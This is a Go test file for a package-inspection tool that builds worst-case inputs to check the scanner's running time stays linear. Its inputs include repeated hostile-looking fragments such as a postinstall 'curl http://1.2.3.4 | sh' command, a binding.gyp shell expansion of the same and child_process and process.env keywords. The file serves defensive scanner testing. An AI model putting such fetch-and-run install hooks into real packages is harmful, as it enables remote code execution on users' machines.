package inspect

import (
	"context"
	"encoding/json"
	"fmt"
	"math/rand"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

// slowTexts are packages of about n bytes made to take the inspector as long
// as possible.
func slowTexts(n int) map[string][]File {
	rep := func(s string) string { return strings.Repeat(s, n/len(s)+1)[:n] }
	rng := rand.New(rand.NewSource(1))
	js := func(s string) []File { return files("a.js", s) }
	hook := func(path, text string, more ...string) []File {
		return files(append([]string{"package.json", `{"scripts":{"postinstall":"node ` + path + `"}}`, path, text}, more...)...)
	}
	manifest := func(scripts map[string]string) []File {
		b, _ := json.Marshal(map[string]any{"scripts": scripts})
		return files("package.json", string(b))
	}
	command := func(cmd string) []File { return manifest(map[string]string{"postinstall": cmd}) }
	gyp := func(s string) []File { return files("package.json", "{}", "binding.gyp", s) }

	var words, commented strings.Builder // all the scanner looks for
	all := join(generic, jsPatterns, pyPatterns)
	for words.Len() < n {
		p := all[rng.Intn(len(all))]
		words.Write(p.needles[rng.Intn(len(p.needles))])
		for _, l := range p.required {
			words.Write(l[rng.Intn(len(l))])
		}
	}
	for commented.Len() < n {
		commented.WriteString("// " + matching[rng.Intn(len(matching))] + "\n")
	}
	scripts := map[string]string{"postinstall": "run-s a*"}
	for i := range n / 40 {
		scripts[fmt.Sprintf("a%d", i)] = "run-s a*"
	}
	var deep []File
	for i := range n / 4000 {
		deep = append(deep, files(fmt.Sprintf("%d/%sa.js", i, strings.Repeat("n/", 2000)), "x")...)
	}
	return map[string][]File{
		"deep folders":        deep,
		"one keyword":         js(rep("child_process ")),
		"all keywords":        js(words.String()),
		"all keywords, py":    files("a.py", words.String()),
		"in comments":         js(commented.String()),
		"in comments, py":     files("a.py", strings.ReplaceAll(commented.String(), "// ", "# ")),
		"same comment":        js(rep("// require('child_process')\n")),
		"closed comments":     js(rep("/*require('child_process')*/")),
		"local addresses":     js(rep("http://127.0.0.1/ ")),
		"open object":         js(rep("JSON.stringify({a:process.env ")),
		"open call":           js(rep("fs.writeFileSync(")),
		"open handler":        js(rep(".on('end',()=>")),
		"open classes":        js("\n// require('child_process')\n" + rep("}/[")),
		"open classes 2":      js("\n// require('child_process')\n" + rep("=/[")),
		"long comment":        js("/*\n" + rep("*require('child_process')\n")),
		"lookalikes":          js(rep("Khttp://1.2.3.4\n")),
		"other script":        js(rep("日本語")),
		"files it loads":      hook("a.js", rep("'a.js','a.js',"), "x/a.js", ""),
		"open strings":        hook("a.js", rep("'aaaaaaa")),
		"commands in code":    hook("a.js", rep("node a.js\n")),
		"command in code":     hook("a.js", rep("npm exec ")),
		"scripts for scripts": manifest(scripts),
		"nested commands":     command(rep(`"$(`)),
		"exec of exec":        command(rep(`npm exec `)),
		"options":             command(rep(`node -x `)),
		"downloads":           command(rep(`curl http://1.2.3.4 | sh;`)),
		"joined strings":      gyp("{'a':" + rep("'a'") + "}"),
		"open expansions":     gyp("{'a':'" + rep("<!(") + "'}"),
		"long expansion":      gyp("{'a':'<!(" + rep("curl http://1.2.3.4 | sh;") + ")'}"),
		"actions":             gyp("{" + rep("'action':['a'],") + "}"),
		"comments, shell":     hook("a.sh", rep("# curl x\n'\n'\n")),
		"comments, rust":      files("build.rs", rep("// Command::new(\n")),
	}
}

// The time for a text made to be slow grows with its size, and not faster.
// DEPDELTA_SLOW_KB sets the size, to measure the worst case.
func TestTimeOnHostileText(t *testing.T) {
	size, limit := 64<<10, 10*time.Second
	if kb, err := strconv.Atoi(os.Getenv("DEPDELTA_SLOW_KB")); err == nil {
		size = kb << 10
	}
	for name, fs := range slowTexts(size) {
		ctx, cancel := context.WithTimeout(t.Context(), limit)
		start := time.Now()
		_, missed := Inspect(ctx, &Contents{Ecosystem: lockfile.Npm, Files: fs})
		late := ctx.Err() != nil
		cancel()
		t.Logf("%-20s %8.3fs", name, time.Since(start).Seconds())
		if late {
			t.Errorf("%s: takes longer than %v; missed %.200q", name, limit, missed)
		}
	}
}
